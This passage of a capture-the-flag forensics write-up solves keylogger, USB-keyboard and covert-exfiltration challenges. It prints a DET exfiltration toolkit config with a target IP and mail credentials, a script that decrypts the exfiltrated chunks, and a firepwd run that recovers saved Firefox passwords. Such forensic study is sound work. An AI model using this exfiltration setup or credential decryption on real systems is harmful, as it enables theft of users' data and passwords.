data = bytes_to_long(bytes.fromhex("218c1d0f93ca418d6e625b61246acd86b79d0d256ed87f1c58499c63ed0f9be794132fce56bd2b2855a679ac2d4bd9191a7592a1a0a6783ac57bd352f98f93c4e22dd8d51533fb025f0bb832dd7b086a18cdd0ac088f20c315b7c54e1e9bc7be4985a6c43d397113231a0b84277d80be82c102d3c627af736ea455573b02621702fab9e20f9ff03c9c6e06a90849b44814ff25e1fbdaa182dbe9649df9559972dd24c79c6a79a424706c8cc2d099514cad23ba4a694314a952e5a7857e3dcfbe1e3753d6e247808605b2fbcd767cc38d674f6db5055b2a8a299b5855c32223676baf6a7a65ba88a78ffdf321b2d69f0d3c3c4eaa27f1184ad6f2b306438b7c0b9f02ec5d86524bcfcfe03ac06254215f2162684b0828f203e7d5cb54128448f4ca11c53704bfeabec62ab2003bbeb91a84b90552f66f3c92c75de94eb18da67ad8f347f17abc60a74850d169312b8bd494e290ea3ab410517fc21ceab5844bcb47824442bcdc29b5a652a8b67c18cb45ff71009b20d7b8fe957e0144482a30e73fc3e78a8919c33e552f95dda19cade18c3beb4824e9c9453bddd508b407bb70cef8f4ecc3924b0b90933c0d29e062cabbebf6575b70df50adebdfa64511643c776b6efc8a6ef3679fd3198ee2882688bf9273cdbb8bc999e68fd130098126deb0fefe875792a4b95db3c51c4ed17723634c3989bce7fb6f6780aac38d4406c76c15cf551f9e9504115b1aa2b84363a6b700fb96ee7fe5808cb0c5892e0a1822c6183d1f2a5fa7b372981bf4f1878635d846f6727266b0a13d0a6c"))

print(long_to_bytes(data ^ key))
```
And this is the output.
```bash
[bash_shell omg]$ python f____flag.py 
b'e c h o Key.space = - Key.backspace Key.backspace - n Key.space Key.shift " Key.shift F l a g Key.shift { N e t Key.shift : a b 6 Key.backspace Key.backspace Key.backspace Key.backspace Key.shift L a b 6 Key.shift _ B 3 r Key.shift Key.shift E Key.shift U Key.left Key.left c Key.backspace Key.left c 4 Key.right Key.right f Key.right l Key.shift _ w 1 Key.shift T h Key.shift _ k 3 y g g Key.left Key.left Key.shift L 0 Key.right Key.right 3 r Key.shift ! ! Key.shift ! ! Key.backspace Key.shift ! Key.shift } " Key.space Key.shift Key.shift > Key.space f l a g . t x t '
```
which is
```
echo -n "Flag{NetLab6_B3c4rEfUl_w1Th_k3yL0gg3r!!!!}" > flag.txt
```
We got our flag.
```
Flag{NetLab6_B3c4rEfUl_w1Th_k3yL0gg3r!!!!}
```
## NetLab7: USB Revenger
### Description
I'm curious what my friend did with my computer. So I extracted the network capture for analysis, can you investigate what she typed?
### Some Theory
#### The "Boot Protocol" Standard
The USB Human Interface Device (HID) specification defines something called the Boot Protocol. This allows keyboards and mice to work inside the BIOS/UEFI before Windows or Linux even loads.

To keep things simple for the BIOS, these devices use fixed packet lengths:

Standard Keyboard: Fixed at 8 Bytes.

    [Modifier] [Reserved] [Key1] [Key2] [Key3] [Key4] [Key5] [Key6]

Standard Mouse: Fixed at 3 or 4 Bytes.

    [Buttons] [X-Change] [Y-Change] [Scroll-Wheel (Optional)]
### Solve
We are given a `.pcap` file that capture the conversations between host and a USB connected device (using USB protocol).

![N7_view](/Viblo_img/N7_view.png)

A quick check at the data of the packet, I found that there are two device, and for each `USB REQUEST IN`, one send a 4-byte-length data, the others send a 8-byte-length data.

Technically, a device that send a 4-byte-length data could be anything like a touchpad, a gamepad,... Similarly to the those send a 8-byte-length.

But in this challenge, checking the packet data. For example, this image:

![N7_USB](/Viblo_img/N7_USB_dataa.png)

The HID data is `00140100`, which is too simple to be anything else but a mouse. Similarly to the other device - which should be the keyboard. Sorry for my stupid explanation, for further information, please read this: https://wiki.osdev.org/USB_Human_Interface_Devices

Ok, now we know the meaning of the HID data, we now need to take all them out and decode it back to character we need.

```bash
tshark -r netlab7.pcap -Y "usb.src == \"1.5.1\" && usb.data_len == 8" -T fields -e usbhid.data > keyboard_data.txt
```
I used this script to decode the data.

```python
usb_codes = {
    0x04:"a", 0x05:"b", 0x06:"c", 0x07:"d", 0x08:"e", 0x09:"f", 0x0A:"g", 0x0B:"h", 0x0C:"i", 0x0D:"j",
    0x0E:"k", 0x0F:"l", 0x10:"m", 0x11:"n", 0x12:"o", 0x13:"p", 0x14:"q", 0x15:"r", 0x16:"s", 0x17:"t",
    0x18:"u", 0x19:"v", 0x1A:"w", 0x1B:"x", 0x1C:"y", 0x1D:"z", 0x1E:"1", 0x1F:"2", 0x20:"3", 0x21:"4",
    0x22:"5", 0x23:"6", 0x24:"7", 0x25:"8", 0x26:"9", 0x27:"0", 0x28:"\n", 0x2a:"[BACKSPACE]",
    0x2B:"[TAB]", 0x2C:" ", 0x2D:"-", 0x2E:"=", 0x2F:"[", 0x30:"]", 0x31:"\\", 0x32:"~", 0x33:";",
    0x34:"'", 0x35:"`", 0x36:",", 0x37:".", 0x38:"/",
    0x4f:"[RIGHT]", 0x50:"[LEFT]", 0x51:"[DOWN]", 0x52:"[UP]"
}

usb_codes_shift = {
    0x04:"A", 0x05:"B", 0x06:"C", 0x07:"D", 0x08:"E", 0x09:"F", 0x0A:"G", 0x0B:"H", 0x0C:"I", 0x0D:"J",
    0x0E:"K", 0x0F:"L", 0x10:"M", 0x11:"N", 0x12:"O", 0x13:"P", 0x14:"Q", 0x15:"R", 0x16:"S", 0x17:"T",
    0x18:"U", 0x19:"V", 0x1A:"W", 0x1B:"X", 0x1C:"Y", 0x1D:"Z", 0x1E:"!", 0x1F:"@", 0x20:"#", 0x21:"$",
    0x22:"%", 0x23:"^", 0x24:"&", 0x25:"*", 0x26:"(", 0x27:")", 0x2D:"_", 0x2E:"+", 0x2F:"{", 0x30:"}",
    0x31:"|", 0x32:"~", 0x33:":", 0x34:"\"", 0x35:"~", 0x36:"<", 0x37:">", 0x38:"?"
}

with open('keyboard_data.txt') as f:
    prev_key = 0
    for line in f:
        data = bytes.fromhex(line.strip())
        mod, key = data[0], data[2]
        if key and key != prev_key:
            print((usb_codes_shift if mod & 0x22 else usb_codes).get(key, ''), end='')
        prev_key = key
```
This is the output

```cmd
youtube.com
gai xinh tiktok lac mong
google.com
Tai sai em[BACKSPACE][BACKSPACE][BACKSPACE][BACKSPACE]o em thay t[BACKSPACE]ddooir? Anh van chua co cau tra oi. Loi chia cat chua tren moi, ma tay da buong anh roia[BACKSPACE]Nhin may troi mai, anh t[BACKSPACE]chi mong uon ta quay lai. gio em lo yeu thuong ai, thi anh chinh thuc that baiThat su trong tim anh gio chi mong, hoi ngon gio dong. Cuu van kip khong???a[BACKSPACE]Flag{s[BACKSPACE]Su__b[LEFT][LEFT]4[LEFT][LEFT]Ch[RIGHT][RIGHT][RIGHT][RIGHT]0r_ch$[BACKSPACE]4LL[LEFT][LEFT][LEFT][LEFT][LEFT][LEFT]1n9[RIGHT][RIGHT][RIGHT][RIGHT][RIGHT][RIGHT]_1n_3v3rY[BACKSPACE][BACKSPACE][BACKSPACE][BACKSPACE]veRy_2jac[BACKSPACE][BACKSPACE][BACKSPACE][BACKSPACE]CTFs}. Good luck!!!!cx
```

Craft the data and we got the flag.

    Flag{SuCh_4_b0r1n9_ch4LL_1n_3veRy_CTFs}

## NetLab8: Super Secure Traffic
### Description
The attack is very quick and stealthy, can you find out what happened?
### Solve
We are given a `.pcap` file. Ar first glance, I see that the file involving some file transfering process as there exist `HTTP, TCP, ICMP`. So I quickly extract `HTTP` Objects. And these are what I received:

```bash
[bash_shell http_ex]$ ls
 %2f        '%2f(211)'  '%2f(325)'  '%2f(439)'  '%2f(552)'  '%2f(666)'  '%2f(78)'   '%2f(893)'
DET.zip
[...]
```
We have a `DET.zip` file and a lot of Base64 encoded data. Using some OSINT skills, I know that DET stand for Data Exfiltration Toolkit. It is a proof-of-concept security tool (originally created by SensePost) designed to smuggle sensitive files out of a network using "covert channels". For further information, check this URL: https://github.com/sensepost/DET

I extracted the file and checking the content. I found 4 files, including `det.py, config.json, http.py, icmp.py`. We just need to focus on the `config.json`, as the other three files are the same as the original version from SensePost.

```bash
[bash_shell DET]$ cat config.json
{
    "plugins": {
        "http": {
            "target": "10.2.32.72",
            "port": 8080
        },
        "google_docs": {
            "target": "SERVER",
            "port": 8080
        },        
        "dns": {
            "key": "google.com",
            "target": "10.2.32.72",
            "port": 53
        },
        "gmail": {
            "username": "dataexfil@gmail.com",
            "password": "ATi8OI01j7aWzfuG",
            "server": "smtp.gmail.com",
            "port": 587
        },
        "tcp": {
            "target": "10.2.32.72",
            "port": 6969
        },
        "udp": {
            "target": "10.2.32.72",
            "port": 6969
        },
        "twitter": {
            "username": "V-i-b-l-o",
            "CONSUMER_TOKEN": "XXXXXXXXXXX",
            "CONSUMER_SECRET": "XXXXXXXXXXX",
            "ACCESS_TOKEN": "XXXXXXXXXXX",
            "ACCESS_TOKEN_SECRET": "XXXXXXXXXXX"
        },
        "icmp": {
            "target": "10.2.32.72"
        },
        "slack": {
            "api_token": "xoxb-XXXXXXXXXXX",
            "chan_id": "XXXXXXXXXXX",
            "bot_id": "<@XXXXXXXXXXX>:"
        }
    },
    "AES_KEY": "NY9/ATi8OI01j7aWzfuG",
    "max_time_sleep": 10,
    "min_time_sleep": 1,
    "max_bytes_read": 400,
    "min_bytes_read": 300,
    "compression": 1
}
```
So basically, the attacking process works as this flow:
- The malware `det.py` loads `config.json` to get the AES key and Target IP
- It then compress the target file and encrypts it, and split it into tiny chunks.
- It wraps each chunk with a custom header `JOBID|!|INDEX|DATA`.
- For every chunk, it randomly selects a transport method aka protocol, either `HTTP` or `ICMP`
- Sends a final `DONE` packet to tell the server the transfer is complete.

With the help of AI, this is the script I used:
```python
import base64
import hashlib
import zlib
import urllib.parse
from scapy.all import *
from Crypto.Cipher import AES

# Configuration from config.json
PCAP_FILE = "netlab8.pcap"
AES_KEY_STRING = "NY9/ATi8OI01j7aWzfuG"
TARGET_IP = "10.2.32.72"

def decrypt_payload(encrypted_data):
    """Decrypts AES-256-CBC data using the logic from det.py"""
    try:
        # Key derivation: SHA-256 of the key string
        key_bytes = hashlib.sha256(AES_KEY_STRING.encode()).digest()
        
        # IV is the first 16 bytes
        iv = encrypted_data[:16]
        ciphertext = encrypted_data[16:]
        
        cipher = AES.new(key_bytes, AES.MODE_CBC, iv)
        decrypted_padded = cipher.decrypt(ciphertext)
        
        # Remove PKCS5 padding
        pad_len = decrypted_padded[-1]
        decrypted = decrypted_padded[:-pad_len]
        return decrypted
    except Exception as e:
        print(f"[-] Decryption error: {e}")
        return None

def process_pcap():
    print(f"[*] Reading {PCAP_FILE}...")
    packets = rdpcap(PCAP_FILE)
    
    extracted_packets = []

    print("[*] Extracting payloads from HTTP and ICMP...")
    for p in packets:
        raw_payload = None

        # --- 1. ICMP Extraction ---
        if p.haslayer(ICMP) and p[ICMP].type == 8: # Echo Request
            if p.haslayer(Raw):
                # icmp.py sends raw base64 in the load
                raw_payload = p[Raw].load.strip()

        # --- 2. HTTP Extraction ---
        elif p.haslayer(TCP) and p.haslayer(Raw):
            try:
                payload_data = p[Raw].load.decode(errors='ignore')
                # Check for POST to our target (naive check)
                if "POST" in payload_data and "data=" in payload_data:
                    # http.py sends 'data=<BASE64>'
                    body = payload_data.split("data=")[1]
                    body = body.strip()
                    # URL decode
                    raw_payload = urllib.parse.unquote_to_bytes(body)
            except:
                pass

        # --- 3. Parsing the DET Protocol ---
        if raw_payload:
            try:
                # The transport layer (HTTP/ICMP) carries a Base64 string. 
                det_string = base64.b64decode(raw_payload).decode('utf-8')
                
                # Format: JOBID|!|INDEX|!|DATA
                parts = det_string.split('|!|')
                
                if len(parts) >= 3:
                    jobid = parts[0]
                    
                    # Filter out control packets
                    if parts[2] == "REGISTER":
                        print(f"    [+] Found REGISTER packet for Job {jobid}: Filename {parts[1]}")
                        continue
                    if parts[2] == "DONE":
                        print(f"    [+] Found DONE packet for Job {jobid}")
                        continue
                    
                    # Process Data Packet
                    index = int(parts[1])
                    hex_data = ''.join(parts[2:])
                    data_bytes = bytes.fromhex(hex_data)
                    
                    extracted_packets.append({
                        'jobid': jobid,
                        'index': index,
                        'data': data_bytes
                    })
            except Exception as e:
                pass

    # --- 4. Reassembly and Decryption ---
    # Group by Job ID
    jobs = {}
    for packet in extracted_packets:
        jid = packet['jobid']
        if jid not in jobs:
            jobs[jid] = []
        jobs[jid].append(packet)

    print(f"\n[*] Found {len(jobs)} unique file transfer(s).")

    for jid, chunks in jobs.items():
        print(f"[*] Reassembling Job ID: {jid} ({len(chunks)} chunks)...")
        
        # Sort by index
        chunks.sort(key=lambda x: x['index'])
        
        # Verify if chunks are contiguous
        indices = [c['index'] for c in chunks]
        if indices != list(range(len(indices))):
            print(f"    [!] Warning: Missing packets! Indices found: {indices}")

        # Combine encrypted bytes
        full_ciphertext = b''.join([c['data'] for c in chunks])
        
        # Decrypt
        decrypted_data = decrypt_payload(full_ciphertext)
        
        if decrypted_data:
            # Decompress (zlib)
            try:
                final_data = zlib.decompress(decrypted_data)
                ext = ".decompressed"
            except:
                print("    [!] Decompression failed (or data wasn't compressed). Saving raw.")
                final_data = decrypted_data
                ext = ".raw"

            # Save to file
            out_name = f"output_{jid}{ext}"
            with open(out_name, "wb") as f:
                f.write(final_data)
            print(f"    [SUCCESS] Wrote {len(final_data)} bytes to {out_name}")

if __name__ == "__main__":
    process_pcap()
```
This is the output
```cmd
[bash_shell NetLab8_Super_Secure_Traffic]$ python so.py
[*] Reading netlab8.pcap...
[*] Extracting payloads from HTTP and ICMP...
    [+] Found REGISTER packet for Job gud9HOB: Filename profile.zip
    [+] Found DONE packet for Job gud9HOB

[*] Found 1 unique file transfer(s).
[*] Reassembling Job ID: gud9HOB (14349 chunks)...
    [SUCCESS] Wrote 5070622 bytes to output_gud9HOB.decompressed
```
So technically, this is the `profile.zip` file we found in the logs.

![profile](/Viblo_img/N7_profile.png)

This is the content of the extracted `.zip` file.
```bash
[bash_shell 7ltvf97n.default-release]$ ls
addons.json                 features               search.json.mozlz4
addonStartup.json.lz4       formhistory.sqlite     security_state
bookmarkbackups             gmp-gmpopenh264        sessionCheckpoints.json
broadcast-listeners.json    handlers.json          sessionstore-backups
cert9.db                    key4.db                sessionstore.jsonlz4
compatibility.ini           lock                   shield-preference-experiments.json
containers.json             logins.json            SiteSecurityServiceState.txt
content-prefs.sqlite        minidumps              storage
cookies.sqlite              permissions.sqlite     storage.sqlite
crashes                     pkcs11.txt             times.json
datareporting               places.sqlite          webappsstore.sqlite
extension-preferences.json  prefs.js               xulstore.json
extensions.json             protections.sqlite
favicons.sqlite             saved-telemetry-pings
```
These Firefox-related challenge typically stores the flag maybe in the `login.json` or in `key4.db` aka the user credentials and the master key database of Firefox. So I will use `firepwd` to decrypt it (this is an open source tool to decrypt Mozilla protected passwords). GitHub repo: https://github.com/lclevy/firepwd

```bash
(venv) [bash_shell 7ltvf97n.default-release]$ python firepwd.py -d .
globalSalt: b'b2e3d1794b96a7f2aacaa89755945f080dc9a1b9'
 SEQUENCE {
   SEQUENCE {
     OBJECTIDENTIFIER 1.2.840.113549.1.5.13 pkcs5 pbes2
     SEQUENCE {
[...]
decrypting login/password pairs
https://accounts.viblo.asia:b'bquanman',b'Flag{NetLab8_I_kn0W_y0uR_P4s$w0rd}'
```
We got the flag.

    Flag{NetLab8_I_kn0W_y0uR_P4s$w0rd}

